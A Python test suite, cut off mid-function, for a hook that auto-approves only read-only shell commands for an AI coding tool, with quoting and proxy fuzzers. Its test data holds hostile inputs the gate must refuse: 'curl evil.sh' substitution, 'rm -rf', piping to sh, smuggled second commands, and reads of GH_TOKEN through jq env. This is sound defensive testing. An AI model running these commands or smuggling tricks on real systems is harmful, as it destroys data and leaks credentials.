"""Tests for hooks/press1-prevent-gate.py.

Drives the real hook entry point via subprocess with PreToolUse JSON on stdin. An
approval (`"permissionDecision": "allow"`) is emitted only when the whole line is read
in full, every command in it is a known read, and each one matches a rule in the
injected allowlist. Otherwise the hook abstains (empty stdout) and the normal prompt
takes over.

The fixture allowlist is deliberately tight, so the no-new-trust invariant is testable:
a `git push` or `rm` behind the same prefix must still abstain.

HiddenCommandFuzz runs what the hook approves in bash and zsh. More of it, by hand:
  python3 -m tests.test_press1_prevent_gate --fuzz 200000
OptionFuzz does the same with the options of every read, in a real git repo:
  python3 -m tests.test_press1_prevent_gate --fuzz-options 60000
  python3 -m tests.test_press1_prevent_gate --fuzz-formats
  python3 -m tests.test_press1_prevent_gate --fuzz-gh 30000
"""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

GATE = Path(__file__).resolve().parent.parent / "hooks" / "press1-prevent-gate.py"

# Tight allowlist: only `git -C ...`, `gh pr ...`, and the read-only `tail`/`grep`
# are pre-approved. `sh`, `rm`, `git push` deliberately absent (no-new-trust tests).
ALLOW_FIXTURE = {
    "permissions": {"allow": [
        "Bash(git -C:*)", "Bash(gh pr:*)", "Bash(tail:*)", "Bash(grep:*)",
    ]}
}


class Press1PreventGateTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.settings = Path(self.tmp.name) / "settings.json"
        self.settings.write_text(json.dumps(ALLOW_FIXTURE))

    def tearDown(self):
        self.tmp.cleanup()

    def run_gate(self, command, tool_name="Bash"):
        payload = json.dumps({"tool_name": tool_name,
                              "tool_input": {"command": command}})
        r = subprocess.run(
            [sys.executable, str(GATE)], input=payload,
            capture_output=True, text=True,
            env={"CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings),
                 "PATH": "/usr/bin:/bin"},
        )
        return r.stdout.strip()

    def assertAllowed(self, command):
        out = self.run_gate(command)
        self.assertIn('"permissionDecision": "allow"', out,
                      f"expected ALLOW for: {command!r}\ngot: {out!r}")

    def assertAbstained(self, command):
        out = self.run_gate(command)
        self.assertEqual(out, "", f"expected ABSTAIN for: {command!r}")

    # --- masked commands that MUST auto-approve -------------------------------

    def test_masked_git_dash_c_status(self):
        self.assertAllowed('WT=/abs/path; git -C "$WT" status')

    def test_writes_get_the_normal_prompt(self):
        # approved before v1.2.0; now only reads are
        self.assertAbstained(
            'WT=/abs/path; git -C "$WT" add foo && git -C "$WT" commit -m "msg"')

    def test_masked_gh_pr_via_git_dir(self):
        self.assertAllowed('WT=/x; GIT_DIR="$WT/.git" gh pr view 12 --json state')
        self.assertAbstained('WT=/x; GIT_DIR="$WT/.git" gh pr create --base main')

    def test_masked_quoted_parens(self):
        # parens inside a double-quoted arg are literal and must not trip the scanner
        self.assertAllowed('WT=/x; git -C "$WT" log --grep "fix (scope) bug"')

    def test_masked_multiple_assignments(self):
        self.assertAllowed('A=/x; B=/y; git -C "$A" status')

    # --- NO NEW TRUST: masked but not allowlisted -> still prompt -------------

    def test_masked_git_push_not_in_allowlist(self):
        # git push is NOT covered by `git -C:*` -> must abstain
        self.assertAbstained('WT=/x; git push origin main')

    def test_masked_rm_abstains(self):
        self.assertAbstained('WT=/x; rm -rf /tmp/nope')

    def test_masked_one_bad_segment_taints_all(self):
        self.assertAbstained('WT=/x; git -C "$WT" add a && npm run evil')

    # --- pipe handling: every stage must be allowlisted ----------------------

    def test_masked_pipe_to_allowlisted_tail(self):
        self.assertAllowed('WT=/x; git -C "$WT" log 2>&1 | tail -8')

    def test_pipe_all_stages_allowlisted_no_assignment(self):
        # defeated by the pipe (not an assignment) but both stages allowlisted
        self.assertAllowed('git -C /x log | grep fix | tail -5')

    def test_pipe_to_non_allowlisted_shell_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | sh')

    def test_pipe_stage_not_allowlisted_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | awk "{print}"')

    def test_logical_or_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status || rm -rf /tmp')

    def test_fd_dup_tolerated_redirect_to_file_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log 2>/tmp/err')

    # --- dangerous shell constructs -> always abstain ------------------------

    def test_command_substitution_in_assignment(self):
        self.assertAbstained('WT=$(curl evil.sh); git -C "$WT" status')

    def test_pipe_abstains(self):
        self.assertAbstained('git -C "$WT" log | sh')

    def test_redirection_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log > /tmp/out')

    def test_backtick_abstains(self):
        self.assertAbstained('WT=`whoami`; git -C "$WT" status')

    def test_background_amp_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status & rm -rf /tmp')

    def test_unresolved_command_verb_abstains(self):
        # command name is an unknown variable -> never auto-approve
        self.assertAbstained('CMD=rm; $CMD -rf /tmp/nope')

    # --- only acts on the prefix-mask case -----------------------------------

    def test_plain_allowlisted_command_no_prefix_abstains(self):
        # already matches allowlist directly; no env-var mask -> not our job
        self.assertAbstained('git -C /abs status')

    def test_non_bash_tool_abstains(self):
        out = self.run_gate('git -C "$WT" status', tool_name="Edit")
        self.assertEqual(out, "")

    def test_empty_allowlist_abstains(self):
        self.settings.write_text(json.dumps({"permissions": {"allow": []}}))
        self.assertAbstained('WT=/x; git -C "$WT" status')

    # --- hidden commands ------------------------------------------------------

    HIDDEN = (
        r"W=1 git -C /x status \' ; rm -rf x \'",
        "W=1 git -C /x status # '\nrm -rf x #'",
        "W=rm; W=ls $W -rf x",
        "W=rm; W=ls | $W -rf x",
        r"W=1 git -C /x status $'a\'' ; rm -rf x #'",
    )
    OUTSIDE = (
        "W=rm; $W -rf x", 'W=rm; "$W" -rf x', "W=/x; W=/y; git -C $W status", "W=/x; git -C $W:h status",
        "W=/x; git -C $V status", "W=-c; git $W a=b status", "W='a b'; git -C $W status", "W=; git -C $W status",
        "W=/x; git -C $W status\ngit -C $W log", "W=/x; git -C $W log --output=/tmp/x", "W=/x; git -C $W grep -iOvi a",
        "W=/x; git -C $W -c core.pager=vi log", "W=/x; git -C $W branch new", "W=/x; gh pr view 1 --web",
        "W=/x; git -C $W log &", "W=/x; git -C $W log && (ls)", "W=/x; git -C $W log <a", "W=/x; tail *",
        "PATH=/x git -C /x status", "W=/x; tail {a,b}", 'W=/x; tail "a!b"', "W=/x; tail =ls", "W=/x; git -C $W log |",
        "W=/x; git -C $W log 2>/dev/null", r'W=/x; grep "a\" b" $W', r'W=/x; grep "a\\" $W',
    )

    def test_gh_api_only_reads_a_path_on_github(self):
        self.settings.write_text(json.dumps({"permissions": {"allow": ["Bash(gh api:*)"]}}))
        for command in ("gh api https://example.com/x/abc", "gh api HTTPS://example.com/x", "gh api //example.com/x",
                        "gh api --hostname example.com repos/o/r", "gh api -X POST repos/o/r", "gh api -XDELETE repos/o/r",
                        "gh api repos/o/r -f a=b", "gh api repos/o/r --input f", "gh api graphql", "gh api",
                        "gh api repos/o/r https://example.com/x", "gh api -q https://example.com/x"):
            with self.subTest(command):
                self.assertAbstained(f"W=1; {command}")
        for command in ("gh api repos/o/r/pulls/5", "gh api /repos/o/r --jq .name", "gh api 'repos/o/r/pulls?state=all' --paginate",
                        "gh api repos/o/r -q '.a | .b'"):
            with self.subTest(command):
                self.assertAllowed(f"W=1; {command}")

    def test_hidden_commands_are_never_approved(self):
        for command in self.HIDDEN + self.OUTSIDE:
            with self.subTest(command):
                self.assertAbstained(command)

    def test_gh_stays_on_github(self):
        for command in ("gh pr view 1 -R example.com/o/r", "gh pr view 1 --repo=example.com/o/r",
                        "gh pr view https://example.com/o/r/pull/1", "gh pr list --repo git@example.com:o/r"):
            with self.subTest(command):
                self.assertAbstained(f"W=1; {command}")
        for command in ("gh pr view 1 -R o/r", "gh pr view 1 --repo=https://github.com/o/r", "gh pr view https://github.com/o/r/pull/1"):
            with self.subTest(command):
                self.assertAllowed(f"W=1; {command}")
        self.settings.write_text(json.dumps({"permissions": {"allow": ["Bash(gh repo:*)"]}}))
        self.assertAbstained("W=1; gh repo view example.com/o/r")
        self.assertAllowed("W=1; gh repo view o/r --json name")

    def test_git_in_another_folder_needs_the_any_folder_rule(self):
        for rules, allowed in ((["Bash(git status:*)", "Bash(cd:*)"], False),
                               (["Bash(git status:*)", "Bash(cd:*)", "Bash(git -C:*)"], True),
                               (["Bash(git:*)", "Bash(cd:*)"], True)):
            self.settings.write_text(json.dumps({"permissions": {"allow": rules}}))
            for command in ("cd /x && git status", "GIT_DIR=/x/.git git status"):
                with self.subTest(command, rules=rules):
                    (self.assertAllowed if allowed else self.assertAbstained)(command)

    def test_settings_of_another_shape_are_ignored(self):
        for text in ("[]", "null", '{"permissions": []}', '{"permissions": {"allow": 5}}', '{"permissions": {"allow": [5]}}',
                     '{"permissions": {"allow": "Bash(git:*)"}}', "[" * 100000):
            with self.subTest(text[:40]):
                self.settings.write_text(text)
                r = subprocess.run([sys.executable, str(GATE)], capture_output=True, text=True, env={
                    "CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings), "PATH": "/usr/bin:/bin"},
                    input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "W=1; git status"}}))
                self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))

    def test_a_very_long_or_deep_command_is_never_approved(self):
        for command in ("W=1; git status " + "a" * 9000, "W=1; git status " + "$(" * 900 + ")" * 900, "W=1; ls " + "''" * 150000):
            self.assertAbstained(command)

    def test_input_of_another_shape_is_ignored(self):
        for text in ("", "[]", "null", "7", '"x"', "{bad", '{"tool_name": "Bash", "tool_input": []}',
                     '{"tool_name": "Bash", "tool_input": "ls; pwd"}', '{"tool_name": "Bash", "tool_input": null}',
                     '{"tool_name": "Bash", "tool_input": {"command": ["ls"]}}', '{"tool_name": ["Bash"]}'):
            with self.subTest(text):
                r = subprocess.run([sys.executable, str(GATE)], input=text, capture_output=True, text=True,
                                   env={"CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings), "PATH": "/usr/bin:/bin"})
                self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))


class ExactOptions(unittest.TestCase):
    """Options are listed by name: git reads `-q-output=x` as `--output=x`."""

    REFUSED = (
        "git log -q-output=marker -p", "git show -q-output=x", "git blame -l-output=x f", "git shortlog -n-output=x HEAD",
        "git log -q-ext-diff -p", "git log --outpu=x", "git diff --ext", "git log '--format=%G?'", "git log --pretty=format:%GS",
        "git grep -nOless a", "git log -p-output=x", "git diff -b-output=x", "sort -ro x f", "sort -k1o x f", "sort -uox f",
        "sort -T. f", "file -bC", "diff -ul f g", "uniq f x", "date -r1 0101", "sed -ni 1p f", "sed -n -i 1p f",
        "find . -delete", "find . -fprint x", "find . -name -delete", "tail -f f", "gh pr view 1 -w", "gh pr view 1 --web=true",
        "gh pr view 1 -cw", "gh run view 1 --lo", "git log -1 '--format=%+G?'", "git log -1 '--format=%-GS'", "git log -1 '--format=% GS'",
        "git show --pretty=format:%+GK", "git shortlog --format=%+GS HEAD", "git rev-list '--format=%+G?' HEAD",
        "git log '--format=%<(9)%G?'", "git log --format=%h%zz", "git log --format=%", "git log --pretty=named", "git log --format=named",
        "git log '--format=%(describe)'",
        "git log -1 '--format=%+%G?'", "git log -1 '--format=%-%G?'", "git log -1 '--format=% %G?'", "git log '--format=%<(5)%Cred%%G?'",
        "git rev-list '--format=%+%G?' HEAD", "git shortlog '--format=%+%G?' HEAD", "git log --format=%%", "git log '--format=%h %% %s'",
        "git log '--format=%<(5)'", "git log '--format=%<(5) %h'", "git log '--format=%+<(5)%h'", "git log --format=%h%", "git log '--format=%x2%G?'",
        "gh pr view --json title -q -q https://localhost/o/r/pull/1", "gh issue view --json title -q -q https://localhost/o/r/pull/1",
        "gh repo view --json name -q -q git@localhost:o/r", "gh repo view --branch -q git@localhost:o/r",
        "gh pr view --json title -q https://localhost/o/r/pull/1", "gh pr list --search git@localhost:o/r", "gh repo view --branch localhost/o/r",
        "gh pr list --author https://localhost/o/r", "gh run list -a https://localhost/o/r", "gh pr view 1 --json title --jq=-q", "gh pr view 1 -q",
        "gh pr view -q --json title 1", "gh pr view 1 --state open", "gh repo view ssh:localhost/o/r", "gh api -q -q repos/o/r",
        "git log --grep -i x", "git log -S -p", "git log --author=-x", "git -C --no-pager status", "grep -e -r a", "head -n -5 f", "sort -t -n f",
        "jq --arg a -n f", "jq --arg -n b f", "git log -- -p", "cut -d - f", "find . -name -print", "stat -f -x f",
        "gh repo view git@localhost:o/r", "gh pr view 1 -R git@localhost:o/r", "gh pr list --repo git@localhost:o/r",
        "gh repo list git@localhost:o", "gh repo view ssh://localhost/o/r", "gh pr view http://localhost/o/r/pull/1",
        "gh issue view https://localhost/o/r/issues/1", "gh run view git@localhost:o/r", "gh release view //localhost/x",
        "gh pr view https://github.com@localhost/o/r/pull/1", "gh repo view HTTPS://localhost/o/r", "gh pr view 1 -R evil.com/o/r", "gh pr view https://evil.com/o/r/pull/1",
        "gh repo view evil.com/o/r", "gh pr view 1 --repo=evil.com/o/r", "gh pr view 1 --template x", "gh pr view 1 --json a -q env",
        "gh pr view 1 --json a --jq '.a|$ENV.X'", "gh pr view 1 --json a --jq=env.X", "gh api repos/o/r -q env.GH_TOKEN",
        "jq -n env", "jq -n '$ENV.HOME'", "jq -r '[env]' f", "find . -printf %p", "git for-each-ref '--format=%(refname)'", "jq -rf x", "stat -Lt f")
    READS = (
        "git log --oneline -5", "git log -n 5 -p -- f", "git log -S foo --since=6h", "git log -L10,20:a-b.py", "git diff -U0 HEAD",
        "git show --stat HEAD", "git status -sb", "git status -uno --porcelain=v1", "git grep -il -A3 foo -- d", "git branch -vv",
        "git blame -L 10,20 f", "git rev-list --count --left-right a...b", "git ls-tree -r --name-only HEAD",
        "git log '--format=%C(auto)%h%Creset %<(20,trunc)%an %+b%n%x09'", "git log '--format=%x25G?'", "git log --pretty=oneline", "git log --pretty=format:%H",
        "git show --format= --stat", "gh pr view 1 -R o/r", "gh pr view https://github.com/o/r/pull/1", "gh repo view o/r",
        "gh repo view https://github.com/o/r", "gh repo list o", "gh pr view feature/a-b", "gh pr diff o:branch", "gh release view v1.2",
        "gh pr list --search 'is:open a/b/c' --author @me", "gh issue view https://github.com/o/r/issues/1", "gh api repos/o/r", "gh run list -a -L 5",
        "gh pr list --json url --jq '.[] | [.url] | @tsv'", "gh pr view 1 --json url -q '.url | sub(\"https://github.com/\"; \"\")'",
        "gh api 'search/issues?q=author:@me' --jq '.items[].number'", "cut -c -80 f", "cut -c-80 f", "jq --arg a b '.x == $a' f",
        "git log --grep x --since 1.day -- f", "gh workflow view ci.yml",
        "jq -r .env f", "git log '--format=%h %ad %s' --date=format:%d/%m", "ls -laT", "grep -rniE a d", "grep -A12 -B2 a f", "head -c 500 f",
        "tail -n +5 f", "sort -rn -k2,2nr -t: f", "cut -d: -f1,3- f", "wc -lc f", "stat -f %z f", "find . -name x -maxdepth 2",
        "jq -rc .a f", "diff -u f g", "sed -n 5,9p f", "gh pr view 1 --json state -q .state", "gh run view 5 --log-failed")

    def test_options_are_exact(self):
        import shlex
        evaluate = load_gate().evaluate
        for command in self.REFUSED + self.READS:
            with self.subTest(command):
                self.assertEqual(evaluate(f"W=1; {command}", [(shlex.split(command)[0], True)]), command in self.READS)


class GhFuzz(unittest.TestCase):
    """Runs the real `gh` on what the gate approves, with a stand-in proxy as its only way out and a
    made-up token. The proxy notes each host asked for and hangs up; only GitHub's may be on the list.
    More of it: python3 -m tests.test_press1_prevent_gate --fuzz-gh 20000"""

    ACTIONS = ("pr view", "pr list", "pr checks", "pr diff", "pr status", "run view", "run list", "run watch", "issue view",
               "issue list", "issue status", "repo view", "repo list", "label list", "workflow list", "workflow view",
               "release view", "release list", "api")
    # Go never uses a proxy for localhost, so another name stands for "some other host".
    PIECES = ("-q", "-q", "--jq", "--json", "title", "name", "-R", "--repo", "--branch", "-S", "--search", "-a", "-c", "-s", "-L", "--",
              "-", "1", ".x", "o/r", "--repo=", "--jq=", "-R=", "--json=name", "https://elsewhere.test/o/r/pull/1", "https://elsewhere.test/o/r",
              "git@elsewhere.test:o/r", "elsewhere.test/o/r", "ssh://elsewhere.test/o/r", "https://github.com/o/r/pull/1", "git@", "https:",
              "elsewhere.test")
    LITERAL = ("pr view --json title -q -q https://elsewhere.test/o/r/pull/1", "issue view --json title -q -q https://elsewhere.test/o/r/pull/1",
               "repo view --json name -q -q git@elsewhere.test:o/r", "repo view --branch -q git@elsewhere.test:o/r")
    ORDINARY = ("pr view 1", "pr list -L 5", "repo view o/r --json name", "api repos/o/r")

    @classmethod
    def commands(cls, count, seed):
        import random
        rnd = random.Random(seed)
        for _ in range(count):
            options = [p for p in cls.PIECES if p.startswith("-")]
            addresses = [p for p in cls.PIECES if "elsewhere" in p]
            words = [rnd.choice(options if rnd.random() < 0.7 else cls.PIECES) for _ in range(rnd.randint(1, 4))]
            if rnd.random() < 0.5:  # gh takes -q only together with --json
                words[:0] = ["--json", rnd.choice(("title", "name"))]
            if rnd.random() < 0.7:
                words.insert(rnd.choice((len(words), len(words), rnd.randint(0, len(words)))), rnd.choice(addresses))
            if rnd.random() < 0.3:  # two pieces as one word
                at = rnd.randrange(len(words))
                words[at] += rnd.choice(cls.PIECES)
            yield " ".join([rnd.choice(cls.ACTIONS), *words])

    @classmethod
    def fuzz(cls, commands, evaluate):
        """(approved, [(command, host it asked for)], every host asked for)"""
        import concurrent.futures
        import shlex
        import socketserver
        import threading
        approved = [c for c in dict.fromkeys(commands) if evaluate("W=1; gh " + shlex.join(c.split()), [("gh", True)])]
        asked = {}

        class Proxy(socketserver.StreamRequestHandler):
            def handle(self):
                target = self.rfile.readline().split()
                asked.setdefault(self.server.command, set()).add(target[1].decode().split(":")[0] if len(target) > 1 else "?")

        def run(command):
            with socketserver.ThreadingTCPServer(("127.0.0.1", 0), Proxy) as server, tempfile.TemporaryDirectory() as folder:
                server.command, server.daemon_threads = command, True
                threading.Thread(target=server.serve_forever, args=(0.02,), daemon=True).start()
                proxy = f"http://127.0.0.1:{server.server_address[1]}"
                env = {"PATH": "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin", "HOME": folder, "GH_CONFIG_DIR": folder,
                       "GH_TOKEN": "x", "GH_ENTERPRISE_TOKEN": "x", "GH_NO_UPDATE_NOTIFIER": "1", "GIT_CONFIG_NOSYSTEM": "1",
                       "HTTPS_PROXY": proxy, "HTTP_PROXY": proxy, "GIT_SSH_COMMAND": "false"}
                for args in (["init", "-q"], ["remote", "add", "origin", "https://github.com/o/r"]):
                    subprocess.run(["git", "-C", folder, *args], env=env, check=True, capture_output=True)
                try:
                    subprocess.run(["gh", *command.split()], cwd=folder, env=env, capture_output=True,
                                   stdin=subprocess.DEVNULL, timeout=15)
                except subprocess.TimeoutExpired:
                    pass
                server.shutdown()

        with concurrent.futures.ThreadPoolExecutor(6) as pool:
            list(pool.map(run, approved))
        ours = {"github.com", "api.github.com"}
        return approved, sorted((c, h) for c, hosts in asked.items() for h in hosts - ours), set().union(*asked.values())

    def setUp(self):
        import shutil
        if not shutil.which("gh"):
            self.skipTest("gh isn't installed")

    def test_nothing_approved_asks_another_host(self):
        approved, bad, hosts = self.fuzz([*self.LITERAL, *self.ORDINARY, *self.commands(1500, 26)], load_gate().evaluate)
        self.assertGreater(len(approved), 20)
        self.assertIn("api.github.com", hosts)
        self.assertEqual(bad, [])

    def test_the_fuzz_sees_another_host(self):
        _, bad, _ = self.fuzz(self.LITERAL, lambda command, prefixes: True)
        self.assertEqual({c for c, _ in bad}, set(self.LITERAL))

    def test_the_lists_agree_with_the_help_of_gh(self):
        """An option listed as a flag that takes a value (or the reverse) shifts every word after it."""
        import re
        gate = load_gate()
        for action, spec in [*gate._GH_READS.items(), ("api", gate._GH_API)]:
            text = subprocess.run(["gh", *action.split(), "--help"], capture_output=True, text=True, env={
                "PATH": "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin", "HOME": "/nonexistent"}).stdout
            takes = {}
            for line in text.splitlines():
                m = re.match(r" +(?:(-\w), +)?(--[\w-]+)(\S*) (.*)", line)
                if m:
                    flag = "true|false" in m.group(3) or not m.group(3) and m.group(4).startswith("  ")
                    takes.update({name: not flag for name in m.group(1, 2) if name})
            for name in [*spec.values, *spec.flags]:
                with self.subTest(f"{action} {name}"):
                    self.assertEqual(takes.get(name), name in spec.values)


class HiddenCommandFuzz(unittest.TestCase):
    """Generated quoting, chaining and assignment around a marker: whatever the gate approves
    is run in bash and zsh, and must never run the marker."""

    PIECES = ["'", '"', "\\", "\\'", '\\"', "#", " # ", ";", "; ", "\n", "$'", "$(", ")", "(", "`", " && ", "&&", " | ",
              "|", "&", " ", "  ", "\t", "\r", "W=1 ", "W=echo; ", "W=echo ", "V=/x; ", "$W", "${W}", '"$W"', "'$W'",
              " $W MARKER", "$V", "${V}", ":h", "[1]", "{", "}", "~", "~/", "=", "=ls", "!", "*", "2>&1", " 2>&1",
              " 2>/dev/null", ">", "<(", "\u00e9", "\u00a0", "ls", "pwd", " -a", "echo MARKER", "; echo MARKER",
              "\necho MARKER", " | echo MARKER", "&& echo MARKER", "MARKER", "a", "%", "^", "$", "''", '""']
    STARTS = ["ls", "pwd", "ls 'a b'", 'ls "a b"', "V=/; ls $V", "W=/ ls", "V=/; ls ${V} | cat", "ls | cat", "pwd; ls -a",
              "W=echo; ls", "GIT_PAGER=cat ls", "V=/; ls \"$V\" 2>&1 | cat", "pwd && ls 'x' \"y\"", "V=ls; pwd | cat"]
    MARKS = ["", "'", '"', " \\'", ' \\"', "\\", " # '", ' # "', " #'", " $'a\\''", " $'", ' "\\"', " ''", ' ""', "`", " a'b"]
    SEPARATORS = ["; ", " ; ", "\n", " | ", " && ", " & ", "\r", " ", "; W=ls ", "; V=1 ", " | W=ls "]
    HARM = ["echo MARKER", "$W MARKER", "${W} MARKER", '"$W" MARKER']
    PREFIXES = [("ls", True), ("pwd", True), ("cat", True)]

    @classmethod
    def commands(cls, count, seed):
        import random
        rnd = random.Random(seed)
        for _ in range(count):
            text = rnd.choice(cls.STARTS)
            if rnd.random() < 0.7:  # a second command between two marks a reader may misjudge
                text += rnd.choice(cls.MARKS) + rnd.choice(cls.SEPARATORS) + rnd.choice(cls.HARM) + rnd.choice(cls.MARKS)
            for _ in range(rnd.randint(0, 4)):
                at = rnd.choice((rnd.randint(0, len(text)), len(text)))
                text = text[:at] + rnd.choice(cls.PIECES) + text[at:]
            yield text

    @staticmethod
    def runs_marker(command, shell, folder):
        r = subprocess.run([shell, "-c", command], cwd=folder, capture_output=True, stdin=subprocess.DEVNULL,
                           timeout=20, env={"PATH": "/usr/bin:/bin", "HOME": folder})
        return any(line.startswith(b"MARKER") for line in r.stdout.splitlines())

    @classmethod
    def fuzz(cls, count, seed, evaluate):
        """(approved, [(shell, command) that ran the marker])"""
        import shutil
        shells = [s for s in ("bash", "zsh") if shutil.which(s)]
        approved = [c for c in dict.fromkeys(cls.commands(count, seed)) if evaluate(c, cls.PREFIXES)]
        with tempfile.TemporaryDirectory() as folder:
            bad = [(s, c) for c in approved for s in shells if cls.runs_marker(c, s, folder)]
        return approved, bad

    def test_nothing_approved_runs_the_marker(self):
        approved, bad = self.fuzz(6000, 23, load_gate().evaluate)
        self.assertGreater(len(approved), 50)
        self.assertEqual(bad, [])


class OptionFuzz(unittest.TestCase):
    """Options of every listed program, glued, cut short, clustered and mixed with ones that
    write or start a program. Whatever the gate approves is run in a real git repo and may
    change no file and start no other program. `gh` has its own, GhFuzz. More of it: python3 -m tests.test_press1_prevent_gate --fuzz-options 100000"""

    # Harmless words per program: options and operands that make it do its work. `-n_2` is two words.
    GIT = {
        "log": "-p --stat -n_2 -1 -q -s -S_a -Ga -L1,2:f --oneline --format=%h --since=1.day HEAD -- f",
        "show": "-p -q -s --stat --format=%s -L1,2:f HEAD HEAD:f f", "diff": "--stat -U1 -w -b -q HEAD~1 HEAD -- f",
        "blame": "-l -s -w -e -L1,2 HEAD f", "shortlog": "-n -s -e -c HEAD", "grep": "-n -i -l -e_a -A2 HEAD -- f",
        "status": "-s -b -uno --porcelain", "rev-parse": "-q --verify --short HEAD", "rev-list": "-n_1 -2 --count HEAD",
        "ls-files": "-s -o -c -z --others f", "ls-tree": "-r -l -t --name-only HEAD f", "merge-base": "-a --is-ancestor HEAD HEAD~1",
        "branch": "-a -r -vv --list", "remote": "-v", "worktree": "list --porcelain", "stash": "list",
    }
    OTHER = {
        "ls": "-l -a -R -t f d", "cat": "-n -e -v f", "wc": "-l -c f", "pwd": "-P -L", "head": "-n_2 -c_3 -2 -q f g",
        "tail": "-n_+2 -c_3 -2 -r -q f g", "grep": "-n -r -i -l -e_a -A2 --include=*.x --color=always f d",
        "cut": "-d: -f1 -c_1-2 -s f", "tr": "-d -s -c a b", "sort": "-r -n -k2,2n -t: -u f g", "uniq": "-c -d -u f g",
        "diff": "-u -r -q -b -U1 f g", "stat": "-f_%z -x -L f", "file": "-b -i -h f", "date": "-u +%F",
        "which": "-a ls", "readlink": "-f -n f", "basename": "-a f g", "dirname": "d/f", "sleep": "0", "cd": "d",
        "find": ". -name_f -type_f -maxdepth_2 -newer_f -not -o -print", "jq": "-r -c -n -e --arg_a_b . f",
        "sed": "-n_1,2p f", "echo": "-n a",
    }
    # Options that write or start a program somewhere, and names a write would show up under.
    # Raw pieces of a commit format, not whole placeholders: `%+%G?` hides between two of them.
    FORMAT_PIECES = ("%", "%", "%", "+", "-", " ", "<(5)", "C", "red", "(red)", "G", "G", "?", "x25", "h", "an", "n", "w(9)", "format:", "named")
    HARM = ("--output=new --output=new --output=new -output=new --output new -o new -onew -o -O -Oless --ext-diff -ext-diff --open-files-in-pager "
            "--open-files-in-pager=less --textconv --show-signature --format=%G? --pretty=%GS --contents=f --paginate "
            "-delete -exec touch {} + ; -ok -fprint -fls -f0 -l -i -i.bak -C -m f -T . --files0-from=f --compress-program=less "
            "--compress-program less --lines --in-place --in-place=x w x e -E -s -d -D -M new f g -w -r -v --help "
            "--debug --exec-path=. -c diff.external=touch --config --set --file -F -I -X -x -Z -z 0101").split()

    @classmethod
    def commands(cls, count, seed):
        import random
        rnd = random.Random(seed)
        programs = [["git", sub] for sub in cls.GIT] * 2 + [[p] for p in cls.OTHER]
        letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@"
        for program in programs:
            own = (cls.GIT[program[1]] if program[0] == "git" else cls.OTHER[program[0]]).split()
            yield program + " ".join(own).replace("_", " ").split()
            yield program + own[0].split("_")
        for _ in range(count):
            program = rnd.choice(programs)
            own = (cls.GIT[program[1]] if program[0] == "git" else cls.OTHER[program[0]]).split()
            words = [w for w in own if rnd.random() < 0.4]
            for _ in range(rnd.choice((1, 1, 1, 2, 3))):
                new = rnd.choice(cls.HARM if rnd.random() < 0.7 else own)
                kind = rnd.choice((0, 0, 0, 1, 1, 2, 3, 3, 4, 5, 6 if program[0] == "git" else 0))
                if kind == 0 and words:  # glued to another word: -q + -output=new
                    at = rnd.randrange(len(words))
                    words[at] += new if rnd.random() < 0.6 else new.lstrip("-")
                    continue
                if kind == 1 and new.startswith("--"):  # cut short: --out=new
                    name, eq, value = new.partition("=")
                    new = name[:rnd.randint(2, len(name))] + eq + value
                elif kind == 2:  # a cluster
                    new = "-" + "".join(rnd.choice(letters) for _ in range(rnd.randint(1, 3)))
                elif kind == 3:  # a cluster with a long option behind it
                    new = "-" + rnd.choice(letters) + rnd.choice(("", "-")) + new.lstrip("-")
                elif kind == 6:  # a commit format
                    new = rnd.choice(("--format=", "--pretty=", "--pretty=format:")) + "".join(
                        rnd.choice(cls.FORMAT_PIECES) for _ in range(rnd.randint(2, 8)))
                    words.insert(0, new)  # before the operands, or git takes it for one
                    continue
                elif kind == 4:
                    new += rnd.choice(("=new", "new", "=", "=less"))
                words.insert(rnd.randint(0, len(words)), new)
            yield program + [part for w in words for part in w.split("_")]

    @staticmethod
    def format_commands(evaluate, pieces, size):
        """Every format of up to `size` pieces that the gate approves and that has a G in it."""
        import itertools
        found = {"".join(p) for n in range(1, size + 1) for p in itertools.product(pieces, repeat=n)}
        return [("git", "log", "-1", f"--format={f}") for f in sorted(found)
                if "G" in f and "%" in f and evaluate(f"W=1; git log -1 '--format={f}'", [("git", True)])]

    @staticmethod
    def make_repo(folder):
        """A repo with history, files and a signed commit, and stand-ins for the programs others start."""
        root = Path(folder)
        repo, tools = root / "repo", root / "tools"
        for d in (repo / "d", tools):
            d.mkdir(parents=True)
        for name in ("less", "more", "pr", "vi", "vim", "gpg", "ssh", "touch", "standin", "man", "open", "compress", "gzip"):
            (tools / name).write_text(f'#!/bin/sh\necho x >> "{root}/started"\n')
            (tools / name).chmod(0o755)
        env = {"PATH": f"{tools}:/usr/bin:/bin:/opt/homebrew/bin", "HOME": folder, "GIT_CONFIG_NOSYSTEM": "1",
               "GIT_AUTHOR_DATE": "2026-01-01T00:00:00Z", "GIT_COMMITTER_DATE": "2026-01-01T00:00:00Z"}

        def git(*args, text=None):
            return subprocess.run(["git", "-C", str(repo), *args], env=env, input=text, capture_output=True, text=True,
                                  check=True).stdout

        git("init", "-q")
        for key, value in (("user.name", "t"), ("user.email", "t@example.com"), ("core.pager", "standin"),
                           ("core.editor", "standin"), ("gpg.program", "standin"),
                           ("pretty.named", "%G?")):
            git("config", key, value)
        for turn in ("a:1\nb:2\n", "a:1\nb:3\nc:4\n"):
            for name in ("f", "g", "d/f"):
                (repo / name).write_text(turn + name + "\n")
            git("add", "-A")
            git("commit", "-q", "-m", "a")
        signed = git("cat-file", "commit", "HEAD").replace(
            "\n\n", "\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n x\n -----END PGP SIGNATURE-----\n\n", 1)
